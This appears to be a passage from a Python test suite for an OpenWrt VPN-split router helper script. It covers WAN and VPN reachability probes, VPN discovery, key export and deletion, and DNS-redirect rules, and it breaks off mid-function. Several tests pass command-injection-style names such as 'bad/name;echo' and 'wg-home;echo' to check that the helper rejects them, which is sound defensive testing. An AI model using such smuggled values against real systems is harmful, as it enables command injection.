    def test_probe_wan_down_skips_ping_and_reports_down(self):
        self.write_wan_ifstatus(up=False, l3_device='', address='')
        self.run_helper('probe')
        probe_text = (self.root / 'pilot-probe').read_text()
        self.assertIn('wan_state=down\n', probe_text)
        self.assertIn('probe_ru=0\n', probe_text)
        self.assertEqual(self.logged_commands('ping'), [])

    def test_probe_wan_any_target_answering_reports_ok_via_wan_interface(self):
        self.write_wan_ifstatus(
            up=True,
            l3_device='pppoe-wan',
            address='100.64.0.10',
            nexthop='100.64.0.1',
            dns=['195.208.4.1']
        )
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
            'network.wan.proto': 'dhcp',
            'dhcp.@dnsmasq[0].server': '/ru/77.88.8.1 1.1.1.1'
        }))
        self.env['PING_OK'] = '100.64.0.1 77.88.8.1'
        self.run_helper('probe')
        probe_text = (self.root / 'pilot-probe').read_text()
        self.assertIn('wan_state=ok\n', probe_text)
        self.assertIn('probe_ru=1\n', probe_text)
        self.assertIn('probe_ru_addr=77.88.8.1\n', probe_text)
        self.assertIn('probe_gw=1\n', probe_text)
        self.assertIn('wan_dev=pppoe-wan\n', probe_text)
        pings = self.logged_commands('ping')
        self.assertTrue(len(pings) >= 2)
        for p_args in pings:
            self.assertIn('-I', p_args)
            idx = p_args.index('-I')
            self.assertEqual(p_args[idx + 1], 'pppoe-wan')

    def test_probe_wan_gateway_answers_all_dns_silent_reports_isp_only(self):
        self.write_wan_ifstatus(
            up=True,
            l3_device='eth1',
            address='100.64.0.10',
            nexthop='100.64.0.1',
            dns=['195.208.4.1']
        )
        self.env['PING_OK'] = '100.64.0.1'
        self.run_helper('probe')
        probe_text = (self.root / 'pilot-probe').read_text()
        self.assertIn('wan_state=isp_only\n', probe_text)
        self.assertIn('probe_gw=1\n', probe_text)
        self.assertIn('probe_ru=0\n', probe_text)
        self.assertIn('probe_ru_addr=195.208.4.1\n', probe_text)

    def test_probe_wan_gateway_silent_and_dns_silent_reports_no_isp(self):
        self.write_wan_ifstatus(
            up=True,
            l3_device='eth1',
            address='100.64.0.10',
            nexthop='100.64.0.1',
            dns=['195.208.4.1']
        )
        self.env['PING_OK'] = ''
        self.run_helper('probe')
        probe_text = (self.root / 'pilot-probe').read_text()
        self.assertIn('wan_state=no_isp\n', probe_text)
        self.assertIn('probe_gw=0\n', probe_text)
        self.assertIn('probe_ru=0\n', probe_text)
        self.assertIn('probe_ru_addr=100.64.0.1\n', probe_text)

    def test_health_restarts_dead_cron_and_does_not_wait_for_probe(self):
        self.write_wan_ifstatus(
            up=True,
            l3_device='eth1',
            address='100.64.0.10',
            nexthop='100.64.0.1',
            dns=['195.208.4.1']
        )
        (self.root / 'cron').write_text('* * * * * PILOT_CLIENT=cron sh /etc/vpnsplit/pilot.sh probe # pilot-probe\n')
        (self.root / 'pilot-probe').write_text('probe_ru=0\nwan_state=no_isp\n')
        self.env['PIDOF_ALIVE'] = ''
        self.env['PING_OK'] = '100.64.0.1 195.208.4.1'
        self.env['PING_SLEEP'] = '2'

        date_script = self.bin / 'date'
        date_script.write_text(
            "#!/usr/bin/env python3\n"
            "import os, sys\n"
            "args = sys.argv[1:]\n"
            "if '-r' in args:\n"
            "    print('500')\n"
            "    sys.exit(0)\n"
            "print('1000')\n"
        )
        date_script.chmod(0o755)

        import time
        started = time.monotonic()
        out = self.run_helper('health').stdout
        elapsed = time.monotonic() - started
        self.assertLess(elapsed, 5, 'health waited for the probe')
        self.assertTrue((self.root / 'crond-restarted').exists())
        self.assertIn('cron=1\n', out)
        self.assertIn('probe_age=500\n', out)
        self.assertIn('wan_state=no_isp\n', out)
        self.assertNotIn('wan_state=ok\n', out)
        self.assertEqual(self.logged_commands('ping'), [])

    def test_pptp_and_l2tp_are_discovered_vpns(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan.proto': 'dhcp',
            'network.office.proto': 'pptp',
            'network.work.proto': 'l2tp',
            'network.dial.proto': 'pppoe',
        }))
        out = self.run_helper('health').stdout
        names = next(line.split('=', 1)[1] for line in out.splitlines() if line.startswith('vpns=')).split()
        self.assertCountEqual(names, ['office', 'work'])
        self.env['TEST_FULL'] = '1'
        pinned = self.run_helper('set-mode', 'office')
        self.assertIn('mode=office\n', pinned.stdout)
        self.assertEqual((self.router / 'force').read_text().strip(), 'office')

    def test_dynamic_vpn_discovery_in_health_and_status(self):
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=['195.208.4.1'])
        self.env['PING_OK'] = '100.64.0.1 195.208.4.1'
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
            'network.wan.proto': 'dhcp',
            'network.wg0.proto': 'wireguard',
            'network.awg2.proto': 'amneziawg'
        }))
        wg0_stats = self.root / 'sys-net' / 'wg0' / 'statistics'
        wg0_stats.mkdir(parents=True, exist_ok=True)
        (wg0_stats / 'rx_bytes').write_text('123456\n')
        (wg0_stats / 'tx_bytes').write_text('654321\n')
        out = self.run_helper('health').stdout
        self.assertIn('vpns=wg0 awg2\n', out)
        self.assertIn('wg0_present=1\n', out)
        self.assertIn('awg2_present=0\n', out)

        stats_out = self.run_helper('stats').stdout
        self.assertIn('if_wg0_rx=123456\n', stats_out)
        self.assertIn('if_wg0_tx=654321\n', stats_out)

    def test_probe_uses_configured_wan_not_a_hardcoded_name_or_address(self):
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=['195.208.4.1'])
        db = json.loads((self.root/'uci.json').read_text())
        db['firewall.@zone[0].network'] = 'wwan'
        db['network.wwan.proto'] = 'dhcp'
        (self.root/'uci.json').write_text(json.dumps(db))
        self.env['PING_OK'] = '100.64.0.1 195.208.4.1'
        self.run_helper('probe')
        ifstatus = self.logged_commands('ifstatus')
        self.assertTrue(ifstatus)
        self.assertEqual(ifstatus[0], ['wwan'])
        self.assertNotIn('192.0.2.1', (self.root/'pilot-probe').read_text())

    def test_probe_without_wan_config_does_not_invent_an_address(self):
        (self.root/'uci.json').write_text('{}')
        (self.root/'active').write_text('')
        self.env['NO_DEFAULT_ROUTE'] = '1'
        self.run_helper('probe')
        text = (self.root/'pilot-probe').read_text()
        self.assertIn('wan_state=unknown\n', text)
        self.assertNotIn('192.0.2.1', text)
        self.assertEqual(self.logged_commands('ifstatus'), [])
        self.assertEqual(self.logged_commands('ping'), [])

    def test_probe_fallback_to_ip_route_when_wan_not_in_uci(self):
        (self.root/'uci.json').write_text('{}')
        (self.root/'active').write_text('')
        (self.router/'dns.conf').write_text('GLOBAL_DNS="1.1.1.1"\n')
        self.env['PING_OK'] = '192.0.2.254 1.1.1.1'
        self.run_helper('probe')
        text = (self.root/'pilot-probe').read_text()
        self.assertIn('wan_dev=wan\n', text)
        self.assertIn('wan_gw=192.0.2.254\n', text)
        self.assertIn('probe_gw=1\n', text)
        self.assertIn('probe_ru=1\n', text)
        self.assertIn('probe_ru_addr=1.1.1.1\n', text)
        self.assertIn('wan_state=ok\n', text)
        pings = self.logged_commands('ping')
        self.assertTrue(len(pings) >= 2)
        for p_args in pings:
            self.assertIn('-I', p_args)
            idx = p_args.index('-I')
            self.assertEqual(p_args[idx + 1], 'wan')

    def test_probe_fallback_to_ip_route_custom_device_and_gateway(self):
        (self.root/'uci.json').write_text('{}')
        (self.root/'active').write_text('')
        (self.root/'ip_route.txt').write_text('default via 198.51.100.1 dev eth2\n')
        self.env['PING_OK'] = '198.51.100.1'
        self.run_helper('probe')
        text = (self.root/'pilot-probe').read_text()
        self.assertIn('wan_dev=eth2\n', text)
        self.assertIn('wan_gw=198.51.100.1\n', text)
        self.assertIn('probe_gw=1\n', text)
        self.assertIn('wan_state=isp_only\n', text)
        pings = self.logged_commands('ping')
        self.assertTrue(pings)
        self.assertEqual(pings[0][-1], '198.51.100.1')
        self.assertIn('-I', pings[0])
        idx = pings[0].index('-I')
        self.assertEqual(pings[0][idx + 1], 'eth2')

    def test_probe_caps_targets_and_skips_hardcoded_resolvers(self):
        dns = [f'203.0.113.{i}' for i in range(1, 7)]
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=dns)
        self.env['PING_OK'] = ''
        self.run_helper('probe')
        targets = [args[-1] for args in self.logged_commands('ping')]
        self.assertNotIn('77.88.8.8', targets)
        self.assertNotIn('1.1.1.1', targets)
        self.assertNotIn('8.8.8.8', targets)
        self.assertNotIn('9.9.9.9', targets)
        external = [t for t in targets if t != '100.64.0.1']
        # Each unanswered target is tried twice; one loss is not "down".
        self.assertEqual(external, [ip for ip in dns[:4] for _ in (0, 1)])

    def test_busy_probe_lock_does_not_record_wan_down(self):
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=['195.208.4.1'])
        (self.root/'pilot-probe').write_text('probe_ru=1\nwan_state=ok\n')
        (self.root/'pilot-probe.lock').mkdir()
        self.run_helper('probe')
        text = (self.root/'pilot-probe').read_text()
        self.assertIn('wan_state=ok\n', text)
        self.assertNotIn('wan_state=down', text)
        self.assertEqual(self.logged_commands('ping'), [])

    def test_each_vpn_is_probed_through_its_own_dns(self):
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=['195.208.4.1'])
        for name in ('awg0', 'awg1'):
            (self.root/'sys-net'/name).mkdir(parents=True)
        db = json.loads((self.root/'uci.json').read_text())
        db['network.awg0.proto'] = 'amneziawg'
        db['network.awg1.proto'] = 'amneziawg'
        db['network.awg0.dns'] = '198.51.100.10'
        db['network.awg1.dns'] = '198.51.100.20'
        (self.root/'uci.json').write_text(json.dumps(db))
        (self.router/'dns.conf').write_text('GLOBAL_DNS="1.1.1.1"\n')
        (self.bin/'awg').write_text('#!/bin/sh\necho "peer 1792756700"\n')
        (self.bin/'awg').chmod(0o755)
        self.env['PING_OK'] = '100.64.0.1 195.208.4.1 198.51.100.10 198.51.100.20'
        self.run_helper('probe')
        pairs = []
        for args in self.logged_commands('ping'):
            if '-I' in args:
                idx = args.index('-I')
                pairs.append((args[idx+1], args[-1]))
        self.assertIn(('awg0', '198.51.100.10'), pairs)
        self.assertIn(('awg1', '198.51.100.20'), pairs)
        self.assertNotIn(('awg0', '198.51.100.20'), pairs)
        self.assertNotIn(('awg1', '198.51.100.10'), pairs)
        self.assertNotIn(('awg0', '1.1.1.1'), pairs)
        self.assertNotIn(('awg1', '1.1.1.1'), pairs)
        self.assertFalse(any(target in ('1.1.1.1', '9.9.9.9', '8.8.8.8') for _, target in pairs))

    def test_vpn_probe_skips_local_and_router_own_addresses(self):
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=['195.208.4.1'])
        (self.root/'sys-net'/'awg0').mkdir(parents=True)
        db = json.loads((self.root/'uci.json').read_text())
        db['network.awg0.proto'] = 'amneziawg'
        db['network.lan.ipaddr'] = '192.168.1.1/24'
        db['network.awg0.dns'] = '127.0.0.1 192.168.1.1 169.254.1.1 0.0.0.0 224.0.0.1 10.8.0.1'
        (self.root/'uci.json').write_text(json.dumps(db))
        (self.bin/'awg').write_text('#!/bin/sh\necho "peer 1792756700"\n')
        (self.bin/'awg').chmod(0o755)
        # Nothing answers, so every remaining candidate is tried.
        self.env['PING_OK'] = ''
        self.run_helper('probe')
        targets = [args[-1] for args in self.logged_commands('ping') if '-I' in args and 'awg0' in args]
        self.assertEqual(targets, ['10.8.0.1'])
        self.assertIn('probe_awg0_ok=0\n', (self.root/'pilot-probe').read_text())

    def test_vpn_probe_with_only_local_addresses_reports_unknown(self):
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=['195.208.4.1'])
        (self.root/'sys-net'/'awg0').mkdir(parents=True)
        db = json.loads((self.root/'uci.json').read_text())
        db['network.awg0.proto'] = 'amneziawg'
        db['network.lan.ipaddr'] = '192.168.1.1'
        db['network.awg0.dns'] = '192.168.1.1 127.0.0.1'
        (self.root/'uci.json').write_text(json.dumps(db))
        (self.bin/'awg').write_text('#!/bin/sh\necho "peer 1792756700"\n')
        (self.bin/'awg').chmod(0o755)
        self.env['PING_OK'] = '192.168.1.1 127.0.0.1'
        self.run_helper('probe')
        text = (self.root/'pilot-probe').read_text()
        self.assertIn('probe_awg0_ok=unknown\n', text)
        self.assertNotIn('probe_awg0_ok=0\n', text)
        self.assertEqual([a for a in self.logged_commands('ping') if '-I' in a and 'awg0' in a], [])

    def test_idle_vpn_without_handshake_is_still_probed(self):
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=['195.208.4.1'])
        for name in ('awg0', 'awg1'):
            (self.root/'sys-net'/name).mkdir(parents=True)
        db = json.loads((self.root/'uci.json').read_text())
        db['network.awg0.proto'] = 'amneziawg'
        db['network.awg1.proto'] = 'amneziawg'
        db['network.awg0.dns'] = '198.51.100.10'
        db['network.awg1.dns'] = '198.51.100.20'
        (self.root/'uci.json').write_text(json.dumps(db))
        (self.root/'active').write_text('awg0\n')
        # awg0 handshook just now; awg1 is idle and never handshook.
        (self.bin/'awg').write_text('#!/bin/sh\nif [ "$2" = awg0 ]; then echo "peer $(date +%s)"; else echo "peer 0"; fi\n')
        (self.bin/'awg').chmod(0o755)
        self.env['PING_OK'] = '100.64.0.1 195.208.4.1 198.51.100.10 198.51.100.20'
        self.run_helper('probe')
        counts = {}
        for args in self.logged_commands('ping'):
            if '-I' in args and args[args.index('-I')+1] in ('awg0', 'awg1'):
                counts[args[args.index('-I')+1]] = args[args.index('-c')+1]
        self.assertEqual(counts, {'awg0': '1', 'awg1': '2'})
        text = (self.root/'pilot-probe').read_text()
        self.assertIn('probe_awg1_ok=1\n', text)
        self.assertIn('probe_awg0_ok=1\n', text)

    def test_dns_conf_targets_used_by_probe(self):
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=[])
        (self.router / 'dns.conf').write_text('RU_DNS="77.88.8.88"\nGLOBAL_DNS="1.0.0.1"\n')
        self.env['PING_OK'] = '100.64.0.1 77.88.8.88'
        self.run_helper('probe')
        probe_text = (self.root / 'pilot-probe').read_text()
        self.assertIn('wan_state=ok\n', probe_text)
        self.assertIn('probe_ru_addr=77.88.8.88\n', probe_text)

    def test_apply_key_without_uci_dns_uses_fallback_and_reports_unknown_when_missing(self):
        self.write_wan_ifstatus(up=True, l3_device='eth1', address='100.64.0.10', nexthop='100.64.0.1', dns=['195.208.4.1'])
        (self.bin / 'awg').write_text('#!/bin/sh\necho "peer 1792756700"\n')
        (self.bin / 'awg').chmod(0o755)

        # 1) Config in secrets with DNS = 198.51.100.50
        path = self.router / 'secrets' / 'awg0.conf'
        path.write_text(
            'PrivateKey = aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM=\n'
            'PublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\n'
            'Address = 10.0.0.2/32\n'
            'Jc = 4\n'
            'Endpoint = vpn.example:443\n'
            'DNS = 198.51.100.50\n'
        )
        self.env['PING_OK'] = '100.64.0.1 195.208.4.1 198.51.100.50'
        self.run_helper('apply-key', 'awg0', str(path))

        db = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('network.awg0.dns', db)

        status_out = self.run_helper('status').stdout
        self.assertIn('probe_awg0_ok=1\n', status_out)
        self.assertIn('awg0_probe=1\n', status_out)
        awg_pings = [args[-1] for args in self.logged_commands('ping') if '-I' in args and 'awg0' in args]
        self.assertIn('198.51.100.50', awg_pings)

        # 2) Fallback to dns.conf when secret has no DNS line
        path.write_text(
            'PrivateKey = aGVsbG9wcml2YXRla2V5MTIzNDU2Nzg5MDEyMzQ1Njc4OTAxMjM=\n'
            'PublicKey = aGVsbG9wdWJsaWNrZXkxMjM0NTY3ODkwMTIzNDU2Nzg5MDEyMzQ=\n'
            'Address = 10.0.0.2/32\n'
            'Jc = 4\n'
            'Endpoint = vpn.example:443\n'
        )
        (self.router / 'dns.conf').write_text('GLOBAL_DNS="198.51.100.60"\n')
        self.env['PING_OK'] = '100.64.0.1 195.208.4.1 198.51.100.60'
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        status_out = self.run_helper('status').stdout
        self.assertIn('probe_awg0_ok=1\n', status_out)
        self.assertIn('awg0_probe=1\n', status_out)
        awg_pings = [args[-1] for args in self.logged_commands('ping') if '-I' in args and 'awg0' in args]
        self.assertIn('198.51.100.60', awg_pings)

        # 3) When DNS is nowhere, status and probe output probe_<if>=unknown and do not ping
        (self.router / 'dns.conf').unlink(missing_ok=True)
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        status_out = self.run_helper('status').stdout
        self.assertIn('probe_awg0=unknown\n', status_out)
        self.assertIn('probe_awg0_ok=unknown\n', status_out)
        self.assertIn('awg0_probe=unknown\n', status_out)
        awg_pings = [args[-1] for args in self.logged_commands('ping') if '-I' in args and 'awg0' in args]
        self.assertEqual(awg_pings, [])

        self.run_helper('probe')
        probe_text = (self.root / 'pilot-probe').read_text()
        self.assertIn('probe_awg0=unknown\n', probe_text)
        self.assertIn('probe_awg0_ok=unknown\n', probe_text)
        self.assertIn('awg0_probe=unknown\n', probe_text)

    def test_arbitrary_vpn_name_settings_export_and_delete(self):
        # Discover wg0 via sysfs and uci
        (self.root / 'sys-net' / 'wg0').mkdir(parents=True, exist_ok=True)
        priv_key = 'd2cwLXByaXZhdGUta2V5LTEyMzQ1Njc4OTAxMjM0NTY='
        pub_key = 'd2ctcHVibGljLWtleS0xMjM0NTY3ODkwMTIzNDU2Nw=='
        db = {
            'network.wg0.proto': 'wireguard',
            'network.wg0.private_key': priv_key,
            'network.wg0.addresses': '10.10.0.2/32',
            'network.wg0_peer.public_key': pub_key,
            'network.wg0_peer.endpoint_host': 'wg.example.com',
            'network.wg0_peer.endpoint_port': '51820',
        }
        (self.root / 'uci.json').write_text(json.dumps(db))

        # 1. Forced mode wg0 in /etc/vpnsplit/force is read back by settings as mode=wg0
        (self.router / 'force').write_text('wg0\n')
        settings_out = self.run_helper('settings').stdout
        self.assertIn('mode=wg0\n', settings_out)

        # 2. Forced mode wan and direct
        (self.router / 'force').write_text('wan\n')
        self.assertIn('mode=wan\n', self.run_helper('settings').stdout)
        (self.router / 'force').write_text('direct\n')
        self.assertIn('mode=direct\n', self.run_helper('settings').stdout)

        # 3. No force with full policy present vs absent
        (self.router / 'force').unlink(missing_ok=True)
        self.assertIn('mode=auto\n', self.run_helper('settings').stdout)
        full_nft = self.root / 'nftables' / '36-pilot-fullvpn.nft'
        full_nft.parent.mkdir(parents=True, exist_ok=True)
        full_nft.write_text('# full policy')
        self.assertIn('mode=full\n', self.run_helper('settings').stdout)
        full_nft.unlink(missing_ok=True)

        # 4. export-key for wg0 succeeds and writes live uci config to secrets
        export_res = self.run_helper('export-key', 'wg0', 'wg-backup')
        self.assertIn('wg-backup.conf', export_res.stdout)
        exported_file = self.router / 'secrets' / 'wg-backup.conf'
        self.assertTrue(exported_file.exists())
        self.assertIn(f'PrivateKey = {priv_key}', exported_file.read_text())
        self.assertIn('Endpoint = wg.example.com:51820', exported_file.read_text())

        # 5. export-key rejects unknown or invalid vpn names
        res_unknown = self.run_helper('export-key', 'nonexistent_tun', 'test', ok=False)
        self.assertIn('unknown vpn interface: nonexistent_tun', res_unknown.stderr)
        res_invalid = self.run_helper('export-key', 'bad/name;echo', 'test', ok=False)
        self.assertIn('unknown vpn interface: bad/name;echo', res_invalid.stderr)

        # 6. delete-key for a config assigned to active wg0 detaches wg0 slot and deletes the file (#66)
        in_use_conf = self.router / 'secrets' / 'in_use.conf'
        in_use_conf.write_text(
            f'PrivateKey = {priv_key}\n'
            f'PublicKey = {pub_key}\n'
            'Address = 10.10.0.2/32\n'
            'Endpoint = wg.example.com:51820\n'
        )
        del_in_use = self.run_helper('delete-key', 'in_use.conf')
        self.assertIn('detached=wg0', del_in_use.stdout)
        self.assertIn('ok', del_in_use.stdout)
        self.assertFalse(in_use_conf.exists())
        db_detached = json.loads((self.root / 'uci.json').read_text())
        self.assertNotIn('network.wg0.private_key', db_detached)
        self.assertNotIn('network.wg0_peer', db_detached)

        # 7. delete-key for a config NOT in use succeeds without detaching anything
        not_in_use_conf = self.router / 'secrets' / 'not_in_use.conf'
        not_in_use_conf.write_text(
            'PrivateKey = b3RoZXItcHJpdmF0ZS1rZXktMTIzNDU2Nzg5MDEyMzQ1Ng==\n'
            f'PublicKey = {pub_key}\n'
            'Address = 10.10.0.3/32\n'
            'Endpoint = wg.example.com:51820\n'
        )
        del_ok = self.run_helper('delete-key', 'not_in_use.conf')
        self.assertIn('ok', del_ok.stdout)
        self.assertNotIn('detached=', del_ok.stdout)
        self.assertFalse(not_in_use_conf.exists())

        # 8. apply-key for dynamic vpn wg0 succeeds and records WG0_EP in routes
        wg_apply_conf = self.router / 'secrets' / 'wg-apply.conf'
        wg_apply_conf.write_text(
            f'PrivateKey = {priv_key}\n'
            f'PublicKey = {pub_key}\n'
            'Address = 10.10.0.5/32\n'
            'Endpoint = wg2.example.com:51820\n'
            'Jc = 4\n'
        )
        self.run_helper('apply-key', 'wg0', str(wg_apply_conf))
        self.assertIn("WG0_EP='wg2.example.com'", self.routes.read_text())

        # 9. apply-key rejects invalid vpn name
        res_bad_if = self.run_helper('apply-key', 'bad/name;echo', str(wg_apply_conf), ok=False)
        self.assertIn('bad interface name', res_bad_if.stderr)

    def test_hyphenated_vpn_names_accepted_in_helper(self):
        self.env['TEST_FULL'] = '1'
        self.env['PS_OUTPUT'] = '/bin/sh /etc/vpnsplit/failover.sh\n'
        (self.root / 'nftables').mkdir(exist_ok=True)
        (self.root / 'active').write_text('')

        # Create sys-net directory wg-home
        (self.root / 'sys-net' / 'wg-home').mkdir(parents=True, exist_ok=True)

        priv_key = 'd2ctaG9tZS1wcml2YXRlLWtleS0xMjM0NTY3ODkwMQ=='
        pub_key = 'd2ctaG9tZS1wdWJsaWMta2V5LTEyMzQ1Njc4OTAxMg=='
        db = {
            'network.wg-home.proto': 'wireguard',
            'network.wg-home.private_key': priv_key,
            'network.wg-home.addresses': '10.20.0.2/32',
            'network.wg-home_peer.public_key': pub_key,
            'network.wg-home_peer.endpoint_host': 'home.example.com',
            'network.wg-home_peer.endpoint_port': '51820',
        }
        (self.root / 'uci.json').write_text(json.dumps(db))

        # Run health: verify wg-home is listed in vpns= and wg-home_present=1
        health_out = self.run_helper('health').stdout
        vpns_line = next(line for line in health_out.splitlines() if line.startswith('vpns='))
        self.assertIn('wg-home', vpns_line.split('=')[1].split())
        self.assertIn('wg-home_present=1\n', health_out)

        # Run set-mode wg-home: verify success, mode=wg-home\n, and /etc/vpnsplit/force contains wg-home
        set_mode_res = self.run_helper('set-mode', 'wg-home')
        self.assertIn('mode=wg-home\n', set_mode_res.stdout)
        self.assertEqual((self.router / 'force').read_text().strip(), 'wg-home')

        # Run export-key wg-home home-backup: verify success and backup .conf file is created
        export_res = self.run_helper('export-key', 'wg-home', 'home-backup')
        self.assertIn('home-backup.conf', export_res.stdout)
        exported_file = self.router / 'secrets' / 'home-backup.conf'
        self.assertTrue(exported_file.exists())
        self.assertIn(f'PrivateKey = {priv_key}', exported_file.read_text())
        self.assertIn('Endpoint = home.example.com:51820', exported_file.read_text())

        # Verify invalid names like wg-home;echo or wg-home) or wg-home 1 are still rejected
        bad_names = ['wg-home;echo', 'wg-home)', 'wg-home 1']
        for bad in bad_names:
            with self.subTest(bad=bad):
                (self.router / 'force').write_text('wg-home\n')
                res_mode = self.run_helper('set-mode', bad, ok=False)
                self.assertIn('mode must be auto, full, a vpn, wan or direct', res_mode.stderr)
                self.assertNotIn('mode=', res_mode.stdout)
                self.assertEqual((self.router / 'force').read_text().strip(), 'wg-home')

                res_export = self.run_helper('export-key', bad, 'home-backup', ok=False)
                self.assertIn(f'unknown vpn interface: {bad}', res_export.stderr)

                (self.root / 'active').write_text(bad + '\n')
                (self.router / 'force').write_text(bad + '\n')
                h_out = self.run_helper('health').stdout
                t_line = next(line for line in h_out.splitlines() if line.startswith('vpns='))
                self.assertNotIn(bad, t_line)

    def test_no_hardcoded_public_resolvers_in_helper(self):
        source = (ROOT / 'Sources/RouterPilotKit/Model/RouterHelperScript.swift').read_text()
        helper = source.split('static let text = #"""\n', 1)[1].rsplit('\n"""#', 1)[0]
        for resolver in ('77.88.8.8', '1.1.1.1', '8.8.8.8', '9.9.9.9'):
            self.assertNotIn(resolver, helper)
            self.assertNotIn(resolver, self.helper.read_text())

    def test_set_dns_ru_taken_from_wan_dns_when_not_in_stdin(self):
        self.write_wan_ifstatus(
            up=True,
            l3_device='pppoe-wan',
            address='100.64.0.10',
            nexthop='100.64.0.1',
            dns=['195.208.4.1', '195.208.5.1']
        )
        dnsmasq = self.root / 'services' / 'dnsmasq'
        dnsmasq.write_text('#!/bin/sh\nexit 0\n')
        dnsmasq.chmod(0o755)

        result = self.run_helper('set-dns', stdin='global=198.51.100.1\n')
        self.assertEqual(result.stdout.strip(), 'ok')

        dns_conf = (self.router / 'dns.conf').read_text()
        self.assertIn('RU_DNS="195.208.4.1 195.208.5.1"\n', dns_conf)
        self.assertIn('GLOBAL_DNS="198.51.100.1"\n', dns_conf)

        # When dns.conf already had previous RU_DNS, omitted stdin ru still resolves from WAN DNS
        (self.router / 'dns.conf').write_text('RU_DNS="10.0.0.53"\nGLOBAL_DNS="198.51.100.2"\n')
        result2 = self.run_helper('set-dns', stdin='global=198.51.100.99\n')
        self.assertEqual(result2.stdout.strip(), 'ok')
        dns_conf2 = (self.router / 'dns.conf').read_text()
        self.assertIn('RU_DNS="195.208.4.1 195.208.5.1"\n', dns_conf2)
        self.assertIn('GLOBAL_DNS="198.51.100.99"\n', dns_conf2)

    def _write_uci(self, values):
        db = json.loads((self.root / 'uci.json').read_text())
        db.update(values)
        (self.root / 'uci.json').write_text(json.dumps(db))

    def _hijack(self, section, enabled='1', src='lan', dest_ip=None, src_dport='53'):
        values = {
            f'firewall.{section}': 'redirect',
            f'firewall.{section}.name': 'Intercept-DNS',
            f'firewall.{section}.src': src,
            f'firewall.{section}.proto': 'tcp udp',
            f'firewall.{section}.src_dport': src_dport,
            f'firewall.{section}.dest_port': '53',
            f'firewall.{section}.target': 'DNAT',
        }
        if enabled is not None:
            values[f'firewall.{section}.enabled'] = enabled
        if dest_ip is not None:
            values[f'firewall.{section}.dest_ip'] = dest_ip
        return values

    def _dns_flag(self, text):
        for line in text.splitlines():
            if line.startswith('redirect53='):
                return line.split('=', 1)[1]
        self.fail('dns output has no redirect53: ' + text)

    def test_dns_reads_enabled_lan_hijack_not_the_conf_flag(self):
        (self.router / 'dns.conf').write_text(
            'RU_DNS="195.208.4.1"\nGLOBAL_DNS="198.51.100.1"\nREDIRECT53="0"\n'
        )
        self._write_uci(self._hijack('lan53', enabled='1'))
        out = self.run_helper('dns').stdout
        self.assertEqual(self._dns_flag(out), '1')

    def test_dns_reads_off_when_conf_flag_is_on_but_hijack_is_disabled(self):
        (self.router / 'dns.conf').write_text(
            'RU_DNS="195.208.4.1"\nGLOBAL_DNS="198.51.100.1"\nREDIRECT53="1"\n'
        )
        self._write_uci(self._hijack('lan53', enabled='0'))
        out = self.run_helper('dns').stdout
        self.assertEqual(self._dns_flag(out), '0')

    def test_dns_ignores_port53_forward_to_another_host(self):
        (self.router / 'dns.conf').write_text('RU_DNS="195.208.4.1"\nGLOBAL_DNS="198.51.100.1"\n')
        self._write_uci({
            'network.lan.ipaddr': '192.168.1.1',
            **self._hijack('pihole', enabled='1', dest_ip='192.168.1.50'),
        })
        out = self.run_helper('dns').stdout
        self.assertEqual(self._dns_flag(out), '0')

    def test_dns_counts_hijack_whose_dest_is_the_router(self):
        (self.router / 'dns.conf').write_text('RU_DNS="195.208.4.1"\nGLOBAL_DNS="198.51.100.1"\n')
        self._write_uci({
            'network.lan.ipaddr': '192.168.1.1/24',
            **self._hijack('lan53', enabled='1', dest_ip='192.168.1.1'),
        })
        out = self.run_helper('dns').stdout
        self.assertEqual(self._dns_flag(out), '1')

    def test_set_dns_off_disables_every_hijack_and_deletes_nft_before_reload(self):
        nft_dir = self.root / 'nftables'
        nft_dir.mkdir()
        (nft_dir / '34-pilot-dns53.nft').write_text('chain pilot_dns_redirect { }\n')
        (nft_dir / '32-rkn-lock.nft').write_text('chain rkn { }\n')
        self._write_uci({
            **self._hijack('lan53', enabled='1'),
            **self._hijack('lan53b', enabled='1'),
            **self._hijack('pihole', enabled='1', dest_ip='10.9.9.9'),
            'network.lan.ipaddr': '192.168.1.1',
        })
        result = self.run_helper(
            'set-dns',
            stdin='ru=195.208.4.1\nglobal=198.51.100.1\nredirect53=0\n',
        )
        self.assertEqual(result.stdout.strip(), 'ok')
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db['firewall.lan53.enabled'], '0')
        self.assertEqual(db['firewall.lan53b.enabled'], '0')
        self.assertEqual(db['firewall.lan53.name'], 'Intercept-DNS')
        self.assertEqual(db['firewall.pihole.enabled'], '1')
        self.assertEqual(db['firewall.pihole.dest_ip'], '10.9.9.9')
        self.assertFalse((nft_dir / '34-pilot-dns53.nft').exists())
        self.assertTrue((nft_dir / '32-rkn-lock.nft').exists())
        self.assertEqual((self.root / 'fw4-dns53-present').read_text(), '0\n')
        self.assertIn(['reload'], self.logged_commands('fw4'))
        self.assertNotIn('REDIRECT53=', (self.router / 'dns.conf').read_text())

    def test_set_dns_on_enables_existing_hijack_without_a_new_nft_file(self):
